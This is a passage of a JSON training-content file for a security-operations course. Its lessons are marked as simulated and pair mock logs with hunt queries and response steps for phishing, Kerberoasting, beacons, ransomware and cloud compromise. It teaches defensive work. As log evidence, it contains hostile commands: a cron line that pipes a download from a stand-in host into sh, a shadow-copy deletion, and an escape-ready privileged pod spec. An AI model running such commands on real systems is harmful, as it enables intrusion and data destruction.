  "artifact": "host=WS-9021 user=j.mensah window=23:05-23:40Z\nmemory: injected explorer PID3310 mutex=Global\\Mtx_8841\nmft/usn: update.tmp->update.exe 23:14, deleted 23:21, timestomped\nlogs: 4769 RC4 burst 23:09, 1102 clear 23:30, Sysmon continuous\nnetwork: POST /api/v2/beacon 60s to cdn-files.example from 23:16",
  "spots": [
   {
    "field": "mutex",
    "value": "Global\\Mtx_8841",
    "tone": "signal",
    "why": "Fleet hunt artefact from memory"
   },
   {
    "field": "host",
    "value": "WS-9021",
    "tone": "pivot",
    "why": "Index host for timeline"
   },
   {
    "field": "logs",
    "value": "1102 clear 23:30",
    "tone": "context",
    "why": "Erasure attempt inside sequence"
   },
   {
    "field": "network",
    "value": "POST /api/v2/beacon",
    "tone": "normal",
    "why": "C2 pattern for proxy hunt"
   }
  ],
  "steps": [
   "Timeline: Kerberoast 23:09, dropper 23:14, injection and C2 23:16, clear 23:30 — one sequence.",
   "Fleet scope: Mutex and C2 path find one additional host; hash finds none, config finds both.",
   "Recovery: Service passwords rotated, certs checked, host rebuilt, detections shipped for RC4 burst and beacon path."
  ],
  "baseline": "Source-tagged, UTC, observed facts is normal; mixed inference and fact, local times warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Fleet scope by beacon path",
   "query": "ProxyLogs | where Url has \"/api/v2/beacon\" | summarize FirstSeen=min(TimeGenerated) by ClientIP"
  },
  "trap": {
   "myth": "Single-source conclusions when sources contradict",
   "reality": "Index alone does not prove actor identity or data loss."
  },
  "takeaway": "Correlation is the craft: every source checks the others, gaps included.",
  "tryView": {
   "view": "incidents",
   "label": "Correlate artifacts in Incidents"
  },
  "attck": [
   "TA0005",
   "TA0010"
  ]
 },
 "dcloud-01": {
  "title": "SC-200: Sentinel Ingestion, Connectors and Data Tiers — live artifact",
  "format": "json",
  "source": "Log Analytics usage query result (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "table=SecurityEvent last_event=2m ago volume_24h=18.4GB lag_p95=4m\ntable=SigninLogs last_event=1m ago volume_24h=0.9GB lag_p95=6m\ntable=CommonSecurityLog last_event=47m ago volume_24h=61GB lag_p95=52m connector=CEF-forwarder status=degraded\ntable=OfficeActivity last_event=3m ago volume_24h=2.1GB",
  "spots": [
   {
    "field": "table",
    "value": "CommonSecurityLog",
    "tone": "signal",
    "why": "Lagging degraded connector table"
   },
   {
    "field": "lag_p95",
    "value": "lag_p95=52m",
    "tone": "pivot",
    "why": "Ingestion delay to investigate"
   },
   {
    "field": "volume_24h",
    "value": "61GB",
    "tone": "context",
    "why": "Dominant cost driver"
   },
   {
    "field": "table",
    "value": "SigninLogs last_event=1m",
    "tone": "normal",
    "why": "Healthy identity ingestion"
   }
  ],
  "steps": [
   "Health check: CommonSecurityLog lag 52 minutes, forwarder degraded; other tables healthy.",
   "Cause: Forwarder disk filled by verbose allow logging after a rule change.",
   "Fix: Filter benign allows at source, expand forwarder buffer, add absence alert."
  ],
  "baseline": "Last event minutes old, lag stable is normal; silent table or rising lag warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Ingestion lag by table",
   "query": "Usage | where TimeGenerated > ago(24h) | summarize VolumeGB=sum(Quantity)/1000 by DataType | sort by VolumeGB desc"
  },
  "trap": {
   "myth": "Writing analytics rules before validating ingestion",
   "reality": "Volume alone does not prove detection value; map tables to rules."
  },
  "takeaway": "Ingestion health is detection health; measure lag, volume and silence per table.",
  "tryView": {
   "view": "terminal",
   "label": "Check ingestion tables in SIEM Terminal"
  },
  "attck": [
   "TA0112"
  ]
 },
 "dcloud-02": {
  "title": "SC-200: Analytics Rules, Automation and Workbooks — live artifact",
  "format": "kql",
  "source": "Sentinel content export (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "rule=RC4-TGS-Burst type=Scheduled frequency=10m lookback=30m severity=High\nquery: SecurityEvent | where EventID==4769 and TicketEncryptionType==\"0x17\" | summarize SPNs=dcount(ServiceName) by Account | where SPNs>15\nentities: Account=Account  grouping=by Account, 1h window  automation: assign Identity queue, tag kerberoast\nprecision_30d: 6 incidents, 1 benign (scanner watchlisted)",
  "spots": [
   {
    "field": "rule",
    "value": "RC4-TGS-Burst",
    "tone": "pivot",
    "why": "Rule to tune and measure"
   },
   {
    "field": "severity",
    "value": "severity=High",
    "tone": "signal",
    "why": "High-confidence identity attack pattern"
   },
   {
    "field": "precision_30d",
    "value": "1 benign",
    "tone": "context",
    "why": "Measured false-positive rate"
   },
   {
    "field": "automation",
    "value": "assign Identity queue",
    "tone": "normal",
    "why": "Safe native triage automation"
   }
  ],
  "steps": [
   "Design: Scheduled rule on RC4 4769 cardinality; NRT rejected because grouping and watchlist exclusion needed.",
   "Entities: Account mapped, grouping by account per hour, custom details show SPN count.",
   "Automation: Assign identity queue, enrich with account privilege via playbook, no auto-disable without approval."
  ],
  "baseline": "Frequency plus lag understood is normal; nrt expected from scheduled rule warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Rule precision by closure reason",
   "query": "SecurityIncident | where TimeGenerated > ago(30d) | summarize Incidents=count() by Title, Classification"
  },
  "trap": {
   "myth": "Expecting joins or watchlists in NRT rules",
   "reality": "Rule definition does not prove ingestion of 4769s; verify table health."
  },
  "takeaway": "Content quality is measured in precision, latency and entity-rich incidents.",
  "tryView": {
   "view": "detections",
   "label": "Tune analytics rules in Detections"
  },
  "attck": [
   "T1098"
  ]
 },
 "dcloud-03": {
  "title": "SC-200: Defender XDR and Defender for Endpoint — live artifact",
  "format": "log",
  "source": "Defender XDR hunting export (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "DeviceProcessEvents: DeviceName=WS-4417 FileName=powershell.exe ProcessCommandLine=\"powershell -enc aQBmACgA...\" InitiatingProcessFileName=WINWORD.EXE AccountName=j.mensah\nDeviceNetworkEvents: WS-4417 RemoteIP=203.0.113.66 RemotePort=443 InitiatingProcessFileName=powershell.exe\nAlert: Suspicious PowerShell from Office, severity=High, incident=XDR-8812 correlated EmailEvents phish 12m earlier",
  "spots": [
   {
    "field": "InitiatingProcessFileName",
    "value": "WINWORD.EXE",
    "tone": "signal",
    "why": "Office spawning script interpreter"
   },
   {
    "field": "DeviceName",
    "value": "WS-4417",
    "tone": "pivot",
    "why": "Device to isolate and timeline"
   },
   {
    "field": "RemoteIP",
    "value": "203.0.113.66",
    "tone": "context",
    "why": "Beacon destination for fleet hunt"
   },
   {
    "field": "severity",
    "value": "severity=High",
    "tone": "normal",
    "why": "Alert severity in correlated incident"
   }
  ],
  "steps": [
   "Timeline: Email delivered 08:02, Word opened attachment 08:05, PowerShell beacon 08:06.",
   "Fleet hunt: Hash and command-line fragment searched tenant-wide; one additional device found.",
   "Response: Both devices isolated, investigation packages collected, accounts session-revoked."
  ],
  "baseline": "Office opens documents, no script children is normal; winword spawns encoded powershell warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Office-spawned PowerShell fleet hunt",
   "query": "DeviceProcessEvents | where InitiatingProcessFileName has \"WINWORD\" and FileName == \"powershell.exe\" | project Timestamp, DeviceName, AccountName, ProcessCommandLine"
  },
  "trap": {
   "myth": "Investigating endpoint only while email and identity signals sit in same incident",
   "reality": "Hunting rows show execution and connection, not payload content or data loss."
  },
  "takeaway": "Correlate email, endpoint and identity in one incident, then hunt the fleet.",
  "tryView": {
   "view": "triage",
   "label": "Triage endpoint alerts in Alert Triage"
  },
  "attck": [
   "T1059.001"
  ]
 },
 "dcloud-04": {
  "title": "SC-200: Defender for Office 365 and Defender for Identity — live artifact",
  "format": "eml",
  "source": "Defender XDR export (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "EmailEvents: Sender=payroll@corp-payroll.example Recipients=41 Delivery=Delivered AttachmentHash=9f2c…a41b\nUrlClickEvents: j.mensah clicked hxxps://payroll-verify.example/login 08:07, ActionType=ClickAllowed ThreatTypes=Phishing\nIdentity alert: Kerberoasting suspected, user=j.mensah source=WS-4417 09:12\nSigninLogs: j.mensah success 08:19 from 198.51.100.23, risk=high, token replay suspected",
  "spots": [
   {
    "field": "UrlClickEvents",
    "value": "ActionType=ClickAllowed ThreatTypes=Phishing",
    "tone": "signal",
    "why": "Confirmed malicious click"
   },
   {
    "field": "user",
    "value": "j.mensah",
    "tone": "pivot",
    "why": "Identity to revoke and hunt"
   },
   {
    "field": "Recipients",
    "value": "Recipients=41",
    "tone": "context",
    "why": "Delivered exposure scope"
   },
   {
    "field": "risk",
    "value": "risk=high",
    "tone": "normal",
    "why": "Identity Protection risk signal"
   }
  ],
  "steps": [
   "Email scope: 41 delivered, 2 clicks, purge completed, domains blocked.",
   "Identity response: Sessions revoked before password reset; mailbox rules and MFA methods reviewed.",
   "AD hunt: 4769 RC4 burst confirmed from WS-4417; targeted service passwords rotated."
  ],
  "baseline": "No clicks or blocked at click time is normal; malicious verdict click by finance user warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Clickers of a malicious URL",
   "query": "UrlClickEvents | where Url has \"payroll-verify.example\" | project Timestamp, AccountUpn, Url, ActionType"
  },
  "trap": {
   "myth": "Password reset before session revocation",
   "reality": "Correlation suggests compromise; confirm token and rule evidence before declaring scope final."
  },
  "takeaway": "Email starts it, identity persists it — investigate and respond across both.",
  "tryView": {
   "view": "mail",
   "label": "Correlate mail/identity in Mail & Malware"
  },
  "attck": [
   "T1114.003",
   "T1566"
  ]
 },
 "dcloud-05": {
  "title": "SC-200: KQL Hunting Across Sentinel and XDR Tables — live artifact",
  "format": "kql",
  "source": "Sentinel logs query result (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "SigninLogs | where TimeGenerated > ago(24h) | summarize Failures=countif(ResultType != 0), Successes=countif(ResultType == 0), IPs=dcount(IPAddress) by UserPrincipalName | where Failures > 20 and Successes > 0\nresult: j.mensah Failures=47 Successes=2 IPs=3 first_failure=07:41 success=08:19 ip=198.51.100.23",
  "spots": [
   {
    "field": "Failures",
    "value": "Failures=47",
    "tone": "signal",
    "why": "Spray-scale failure count"
   },
   {
    "field": "UserPrincipalName",
    "value": "j.mensah",
    "tone": "pivot",
    "why": "Account to contain and correlate"
   },
   {
    "field": "IPs",
    "value": "IPs=3",
    "tone": "context",
    "why": "Multiple source addresses"
   },
   {
    "field": "Successes",
    "value": "Successes=2",
    "tone": "normal",
    "why": "Success after failures needs review"
   }
  ],
  "steps": [
   "Hunt: Failed-then-success query isolates one user with success from new ASN.",
   "Correlate: Device non-compliant, risk high, mailbox rule created 20 minutes later.",
   "Content: Hunt becomes scheduled analytics rule with account entity and grouping."
  ],
  "baseline": "Occasional typos, one IP is normal; dozens across ips then success warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Failed-then-success sign-in hunt",
   "query": "SigninLogs | where TimeGenerated > ago(24h) | summarize Failures=countif(ResultType!=0), Successes=countif(ResultType==0) by UserPrincipalName | where Failures>20 and Successes>0"
  },
  "trap": {
   "myth": "Joining without specifying kind and duplicating rows",
   "reality": "Counts do not prove the success was the attacker; correlate device and risk fields."
  },
  "takeaway": "One language, two estates: table knowledge plus operator intent equals hunting speed.",
  "tryView": {
   "view": "hunt",
   "label": "Run KQL hunts in Threat Hunt"
  },
  "attck": [
   "T1078.004"
  ]
 },
 "dcloud-06": {
  "title": "SC-200 Case Exercise: Identity-Led Cloud Compromise — live artifact",
  "format": "json",
  "source": "XDR incident export (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "incident=XDR-8812 user=j.mensah device=WS-4417\n08:02 EmailEvents phish delivered (41 recipients) 08:07 UrlClick malicious\n08:19 SigninLogs success new ASN risk=high 08:26 OfficeActivity New-InboxRule forward\n09:12 SecurityEvent 4769 RC4 burst 43 SPNs 09:16 DeviceNetworkEvents beacon 203.0.113.66",
  "spots": [
   {
    "field": "incident",
    "value": "XDR-8812",
    "tone": "pivot",
    "why": "Case record linking planes"
   },
   {
    "field": "SigninLogs",
    "value": "risk=high",
    "tone": "signal",
    "why": "Anomalous successful sign-in"
   },
   {
    "field": "OfficeActivity",
    "value": "New-InboxRule forward",
    "tone": "context",
    "why": "Mailbox persistence created"
   },
   {
    "field": "EmailEvents",
    "value": "41 recipients",
    "tone": "normal",
    "why": "Delivered exposure scope"
   }
  ],
  "steps": [
   "Chain proof: Each timestamp verified in its source table; inference labelled.",
   "Scope: 2 clickers, 1 compromised identity, 2 roasted privileged service accounts, 2 beaconing devices.",
   "Closure: Containment sequenced, rules shipped, unknowns bounded: mailbox access window."
  ],
  "baseline": "Entities linked across planes is normal; single-plane medium alerts warrants investigation.",
  "pivotQuery": {
   "dialect": "KQL",
   "label": "Case timeline across tables",
   "query": "union EmailEvents, UrlClickEvents, SigninLogs | where Account has \"j.mensah\" | sort by Timestamp asc"
  },
  "trap": {
   "myth": "Containing one plane while tokens and rules persist",
   "reality": "Index does not prove data exfiltration; mailbox access audit required."
  },
  "takeaway": "SC-200 competence is cross-plane evidence plus sequenced containment plus content.",
  "tryView": {
   "view": "incidents",
   "label": "Work cloud incident in Incidents"
  },
  "attck": [
   "T1078.004",
   "T1098"
  ]
 },
 "dnet-01": {
  "title": "PCAP Depth: tshark Reconstruction and Flow Timelines — live artifact",
  "format": "pcap",
  "source": "Packet capture analysis (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "stream=4417 10.24.8.51:51344 -> 203.0.113.66:443 tls SNI=cdn-files.example dur=6h02m bytes=182KB\nintervals: 60s,61s,59s,60s,62s (jitter<4%) payload sizes 412-438B POST pattern\nstream=4418 10.24.8.51 -> 10.10.2.10:445 SYN x14, SYN-ACK x0, RST x14 (filtered)",
  "spots": [
   {
    "field": "SNI",
    "value": "cdn-files.example",
    "tone": "signal",
    "why": "Beacon destination name"
   },
   {
    "field": "stream",
    "value": "stream=4417",
    "tone": "pivot",
    "why": "Conversation to reconstruct"
   },
   {
    "field": "intervals",
    "value": "60s,61s,59s",
    "tone": "context",
    "why": "Regularity evidence"
   },
   {
    "field": "RST",
    "value": "RST x14 (filtered)",
    "tone": "normal",
    "why": "Segmentation blocking SMB"
   }
  ],
  "steps": [
   "Conversation triage: One external TLS stream ticks every 60 seconds for six hours.",
   "Boundary check: SMB to DC reset by segmentation; no lateral success on wire.",
   "Host correlation: Process evidence attributes stream to injected explorer."
  ],
  "baseline": "Varied intervals and sizes, known SaaS is normal; 60s tick, tiny uniform payloads warrants investigation.",
  "pivotQuery": {
   "dialect": "Wireshark",
   "label": "Beacon stream filter",
   "query": "ip.addr==203.0.113.66 && tls.handshake.extensions_server_name==\"cdn-files.example\""
  },
  "trap": {
   "myth": "Calling regularity proof without process correlation",
   "reality": "PCAP metadata does not reveal encrypted payload or owning process."
  },
  "takeaway": "PCAP proves timing, size and success — correlate process for verdict.",
  "tryView": {
   "view": "network",
   "label": "Reconstruct flows in Network"
  },
  "attck": [
   "T1071.001"
  ]
 },
 "dnet-02": {
  "title": "PCAP Depth: DNS Tunnelling and TLS Exfiltration Patterns — live artifact",
  "format": "log",
  "source": "DNS log plus flow export (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "host=WS-9021 parent=sync-data.example queries_1h=4210 unique_subdomains=4188 avg_label_len=58 entropy=4.6 record_types=TXT 92%\nflow: WS-9021 -> 203.0.113.90:443 bytes_out=48MB bytes_in=1.2MB dur=38m SNI=files-share.example first_seen=today",
  "spots": [
   {
    "field": "parent",
    "value": "sync-data.example",
    "tone": "signal",
    "why": "Tunnelling parent domain"
   },
   {
    "field": "host",
    "value": "WS-9021",
    "tone": "pivot",
    "why": "Host to isolate and scope"
   },
   {
    "field": "queries_1h",
    "value": "queries_1h=4210",
    "tone": "context",
    "why": "Volume far above baseline"
   },
   {
    "field": "bytes_out",
    "value": "bytes_out=48MB",
    "tone": "normal",
    "why": "Upload-heavy flow shape"
   }
  ],
  "steps": [
   "Quantify: 4,210 unique TXT subdomains in an hour to a new parent domain.",
   "Host join: EDR shows archive creation then the querying process; TLS upload follows.",
   "Contain: Domain and IP blocked, host isolated, fleet hunt for parent domain."
  ],
  "baseline": "Hundreds queries/day, known parents is normal; thousands unique txt subdomains/hour warrants investigation.",
  "pivotQuery": {
   "dialect": "SPL",
   "label": "Unique subdomain volume by parent",
   "query": "index=dns src=WS-9021 | stats dc(query) as unique, count by parent_domain | sort -unique"
  },
  "trap": {
   "myth": "Alerting on long DNS labels without volume or parent context",
   "reality": "Patterns do not prove data content; host staging evidence required."
  },
  "takeaway": "Allowed protocols carry theft; quantify pattern, join host, then contain.",
  "tryView": {
   "view": "network",
   "label": "Spot DNS/TLS exfil in Network"
  },
  "attck": [
   "T1071.004",
   "T1041"
  ]
 },
 "dcti-01": {
  "title": "MISP Product Lab: Events, Attributes and Sharing — live artifact",
  "format": "table",
  "source": "CTI case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "campaign=FIN-8841 domains=cdn-files.example, payroll-verify.example ip=203.0.113.66\nsha256=9f2c…a41b mutex=Global\\Mtx_8841 beacon_path=/api/v2/beacon\nvictim_context=finance sector, payroll lure, 2 hosts, no confirmed data loss\nsharing_intent=sector ISAC, TLP:AMBER, remove victim identifiers",
  "spots": [
   {
    "field": "campaign",
    "value": "FIN-8841",
    "tone": "pivot",
    "why": "Event identity and cluster key"
   },
   {
    "field": "domains",
    "value": "cdn-files.example",
    "tone": "signal",
    "why": "Blockable campaign infrastructure"
   },
   {
    "field": "sharing_intent",
    "value": "TLP:AMBER",
    "tone": "context",
    "why": "Handling constraint for distribution"
   },
   {
    "field": "victim_context",
    "value": "no confirmed data loss",
    "tone": "normal",
    "why": "Bounded impact statement"
   }
  ],
  "steps": [
   "Build event: Attributes typed, email and file objects attached, ATT&CK galaxy tagged.",
   "Sanitise: Victim hostnames removed, TLP:AMBER, ISAC sharing group selected.",
   "Feed: Domains and IP exported with 30-day expiry; hash permanent; sightings requested."
  ],
  "baseline": "Context, confidence, TLP, typed attributes is normal; bare indicator dump warrants investigation.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "MISP event quality check",
   "query": "SELECT event_id, attribute_count, tlp, distribution FROM misp_events WHERE campaign=\"FIN-8841\""
  },
  "trap": {
   "myth": "Publishing indicator dumps without context",
   "reality": "Indicators do not attribute the actor; galaxies need confidence labels."
  },
  "takeaway": "Build events strangers can act on, share them without leaking victims.",
  "tryView": {
   "view": "intel",
   "label": "Pivot IOC attributes in Threat Intel"
  },
  "attck": [
   "T1583"
  ]
 },
 "dcti-02": {
  "title": "OpenCTI Product Lab: Knowledge Graph and Intel Products — live artifact",
  "format": "table",
  "source": "OpenCTI export (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "intrusion-set=FIN-8841 --uses--> malware=LoaderX v2.4 --indicates--> domain cdn-files.example\ncampaign=Payroll Lure Jan --targets--> sector Finance --uses--> attack-pattern T1566.001\nobservable ip 203.0.113.66 confidence=75 marking=TLP:AMBER provenance=internal case XDR-8812",
  "spots": [
   {
    "field": "intrusion-set",
    "value": "FIN-8841",
    "tone": "pivot",
    "why": "Campaign entity to expand"
   },
   {
    "field": "malware",
    "value": "LoaderX v2.4",
    "tone": "signal",
    "why": "Tooling linking campaigns"
   },
   {
    "field": "confidence",
    "value": "confidence=75",
    "tone": "context",
    "why": "Relationship strength label"
   },
   {
    "field": "marking",
    "value": "TLP:AMBER",
    "tone": "normal",
    "why": "Handling marking on objects"
   }
  ],
  "steps": [
   "Graph pivot: Domain links to LoaderX, prior campaign and finance targeting pattern.",
   "Confidence: Relationships scored; actor attribution left as intrusion set, not named group.",
   "Product: Operational report with TTPs, indicators, expiry and detection guidance issued."
  ],
  "baseline": "Typed, confidence-scored, provenance attached is normal; unlabelled links from extraction warrants investigation.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Graph pivot from observable",
   "query": "MATCH (o:Observable {value:\"cdn-files.example\"})-[r]-(n) RETURN type(r), n.name, r.confidence"
  },
  "trap": {
   "myth": "Treating graph proximity as attribution",
   "reality": "Graph links do not prove actor identity behind the intrusion set."
  },
  "takeaway": "Model relationships with provenance, then answer campaign questions from the graph.",
  "tryView": {
   "view": "intel",
   "label": "Explore threat graph in Threat Intel"
  },
  "attck": [
   "TA0042"
  ]
 },
 "d301-07": {
  "title": "Hunt Engineering: Hypothesis, Telemetry Gaps and Negative Results — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "L3",
  "artifact": "hypothesis=certutil-download fleet=4200 window=30d hits=1 host=WS-FIN-014\ncoverage=process telemetry 30d, proxy 90d, dns 14d blind_spot=dns>14d",
  "spots": [
   {
    "field": "hypothesis",
    "value": "WS-FIN-014",
    "tone": "signal",
    "why": "One-host scope inside stated coverage."
   },
   {
    "field": "coverage",
    "value": "dns>14d",
    "tone": "pivot",
    "why": "One-host scope inside stated coverage."
   },
   {
    "field": "baseline",
    "value": "hypothesis=certutil-download fleet=4200 ",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Hypothesis: Certutil downloads estate-wide in 30 days would show in process telemetry.",
   "Hunt: Fleet query returns one host; negative across 4,200 endpoints recorded.",
   "Convert: Sigma rule proposed with parent-process tuning and FP estimate."
  ],
  "baseline": "Hypothesis: normal is falsifiable, telemetry named; suspicious is vague 'find evil'.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for d301-07 across identity, host and network planes"
  },
  "trap": {
   "myth": "Hunting without a hypothesis",
   "reality": "Absence outside retention or in unlogged techniques."
  },
  "takeaway": "Engineered hunts produce decisions even when they find nothing — that is the senior difference.",
  "tryView": {
   "view": "hunt",
   "label": "Test hypotheses in Threat Hunt"
  },
  "attck": [
   "TA0005"
  ]
 },
 "d301-08": {
  "title": "Ransomware DFIR: Encryption Timeline, Shadow Copies and Recovery Decisions — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "L3",
  "artifact": "vssadmin delete shadows 02:58 host=FS-01\nfile_mod_burst=18240 files 03:12 ransom_note=README-RESTORE.txt\nbackup=immutable copy 21:00 restore_test=passed 2026-12-20",
  "spots": [
   {
    "field": "host",
    "value": "FS-01",
    "tone": "signal",
    "why": "Encryption sequence and a tested recovery point."
   },
   {
    "field": "file_mod_burst",
    "value": "README-RESTORE.txt",
    "tone": "pivot",
    "why": "Encryption sequence and a tested recovery point."
   },
   {
    "field": "backup",
    "value": "passed 2026-12-20",
    "tone": "pivot",
    "why": "Encryption sequence and a tested recovery point."
   },
   {
    "field": "baseline",
    "value": "vssadmin delete shadows 02:58 host=FS-01",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Timeline: VSS deletion 02:58, encryption burst 03:12, detection 03:40.",
   "Scope: Identity persistence found; privileged resets before restore.",
   "Recover: Immutable backup restored, RPO 6h, RTO 11h reported."
  ],
  "baseline": "Backups: normal is immutable, restore-tested; suspicious is job success emails only.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for d301-08 across identity, host and network planes"
  },
  "trap": {
   "myth": "Restoring before eradicating persistence",
   "reality": "That exfiltration did or did not happen."
  },
  "takeaway": "Ransomware response is timeline, eradication and proven recovery — in that order.",
  "tryView": {
   "view": "incidents",
   "label": "Review IR timeline in Incidents"
  },
  "attck": [
   "T1486",
   "T1490"
  ]
 },
 "d301-09": {
  "title": "Linux DFIR: Journal, Auditd, Cron and SSH Persistence — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "L3",
  "artifact": "auth.log Accepted publickey for deploy from 203.0.113.55 fingerprint=SHA256:abc\ncron /etc/cron.d/updater curl https://cdn-files.example/x | sh\nauthorized_keys new key comment=backup@laptop systemd timer=update-check.timer",
  "spots": [
   {
    "field": "fingerprint",
    "value": "SHA256:abc",
    "tone": "signal",
    "why": "New SSH access plus three persistence mechanisms."
   },
   {
    "field": "sh",
    "value": "cron /etc/cron.d/updater curl https://cd",
    "tone": "pivot",
    "why": "New SSH access plus three persistence mechanisms."
   },
   {
    "field": "comment",
    "value": "update-check.timer",
    "tone": "pivot",
    "why": "New SSH access plus three persistence mechanisms."
   },
   {
    "field": "baseline",
    "value": "auth.log Accepted publickey for deploy f",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Trail: auth.log: publickey accept from new IP, sudo to root.",
   "Persistence: Cron + authorized_keys + systemd timer found.",
   "Eradicate: All three removed, keys rotated, fleet hunt negative."
  ],
  "baseline": "Attribution: normal is auditd auid chain; suspicious is shell history.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for d301-09 across identity, host and network planes"
  },
  "trap": {
   "myth": "Trusting shell history",
   "reality": "Which human held the key."
  },
  "takeaway": "Linux DFIR is auid attribution plus a complete persistence catalogue — partial eradication is re-compromise.",
  "tryView": {
   "view": "terminal",
   "label": "Inspect Linux logs in SIEM Terminal"
  },
  "attck": [
   "T1053.003",
   "T1098.004"
  ]
 },
 "dcloud-07": {
  "title": "Entra ID Protection: Risk, Conditional Access Evaluation and Token Replay — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "user=m.petrova risk=high anonymizedIPAddress result=success app=Exchange\nCA policies applied: MFA satisfied (replayed session) device=unknown\ntokenIssuerAnomaly=medium ASN change mid-session",
  "spots": [
   {
    "field": "user",
    "value": "Exchange",
    "tone": "signal",
    "why": "Successful high-risk access consistent with token replay."
   },
   {
    "field": "device",
    "value": "unknown",
    "tone": "pivot",
    "why": "Successful high-risk access consistent with token replay."
   },
   {
    "field": "tokenIssuerAnomaly",
    "value": "medium ASN change mid-session",
    "tone": "pivot",
    "why": "Successful high-risk access consistent with token replay."
   },
   {
    "field": "baseline",
    "value": "user=m.petrova risk=high anonymizedIPAdd",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Risk: Anonymized IP + unfamiliar features, CA required MFA, token replay suspected.",
   "Contain: Sessions revoked, password reset, inbox rules checked.",
   "Harden: Legacy auth blocked, break-glass alerting verified."
  ],
  "baseline": "Risk: normal is probability input to policy; suspicious is verdict.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for dcloud-07 across identity, host and network planes"
  },
  "trap": {
   "myth": "Password reset without session revocation",
   "reality": "That MFA was freshly performed by the user."
  },
  "takeaway": "Identity response is sessions and policy evaluation — passwords are only one factor.",
  "tryView": {
   "view": "triage",
   "label": "Open Entra Vault in Alert Triage"
  },
  "attck": [
   "T1528",
   "T1550.004"
  ]
 },
 "dcloud-08": {
  "title": "AWS Control Plane: CloudTrail, IAM Persistence and GuardDuty Triage — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "CreateAccessKey user=deploy source=203.0.113.55\nPutBucketPolicy bucket=finance-exports principal=* \nModifySnapshotAttribute snapshot=snap-01 shared=external-account",
  "spots": [
   {
    "field": "user",
    "value": "203.0.113.55",
    "tone": "signal",
    "why": "Credential creation plus public storage and snapshot sharing."
   },
   {
    "field": "bucket",
    "value": "*",
    "tone": "pivot",
    "why": "Credential creation plus public storage and snapshot sharing."
   },
   {
    "field": "snapshot",
    "value": "external-account",
    "tone": "pivot",
    "why": "Credential creation plus public storage and snapshot sharing."
   },
   {
    "field": "baseline",
    "value": "CreateAccessKey user=deploy source=203.0",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Trail: CreateAccessKey + PutBucketPolicy from new ASN.",
   "Persistence: Second key and widened role trust found.",
   "Contain: Keys disabled, sessions revoked, sharing reverted."
  ],
  "baseline": "Logging: normal is organization trail, all regions; suspicious is single account trail.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for dcloud-08 across identity, host and network planes"
  },
  "trap": {
   "myth": "Rotating one key of two",
   "reality": "Data actually read from the bucket."
  },
  "takeaway": "AWS IR is CloudTrail truth plus a complete IAM persistence sweep.",
  "tryView": {
   "view": "triage",
   "label": "Review CloudTrail alerts in Alert Triage"
  },
  "attck": [
   "T1098.001",
   "T1078.004"
  ]
 },
 "dcloud-09": {
  "title": "Kubernetes and Container IR: Audit Logs, Image Provenance and Runtime Escape — live artifact",
  "format": "log",
  "source": "Case extract (SIMULATED training data)",
  "tier": "Specialist",
  "artifact": "verb=create resource=pods/exec user=system:serviceaccount:prod:api src=203.0.113.55\nverb=get resource=secrets name=db-creds\npod spec privileged=true hostPath=/ capabilities=SYS_ADMIN",
  "spots": [
   {
    "field": "verb",
    "value": "203.0.113.55",
    "tone": "signal",
    "why": "Exec, secret access and an escape-ready pod spec."
   },
   {
    "field": "verb",
    "value": "db-creds",
    "tone": "pivot",
    "why": "Exec, secret access and an escape-ready pod spec."
   },
   {
    "field": "privileged",
    "value": "SYS_ADMIN",
    "tone": "pivot",
    "why": "Exec, secret access and an escape-ready pod spec."
   },
   {
    "field": "baseline",
    "value": "verb=create resource=pods/exec user=syst",
    "tone": "normal",
    "why": "Compare against the lesson baseline before concluding."
   }
  ],
  "steps": [
   "Audit: exec + secret read by service account from new IP.",
   "Escape: hostPath + SYS_ADMIN, metadata accessed.",
   "Contain: Node cordoned, volumes snapshotted, identity revoked."
  ],
  "baseline": "Provenance: normal is digest-pinned, signed images; suspicious is mutable tags.",
  "pivotQuery": {
   "dialect": "Audit",
   "label": "Lesson pivot",
   "query": "pivot evidence for dcloud-09 across identity, host and network planes"
  },
  "trap": {
   "myth": "Deleting pods before capturing logs",
   "reality": "Which data left the cluster."
  },
  "takeaway": "Container IR is audit verbs, provenance and escape paths — preserve before evicting.",
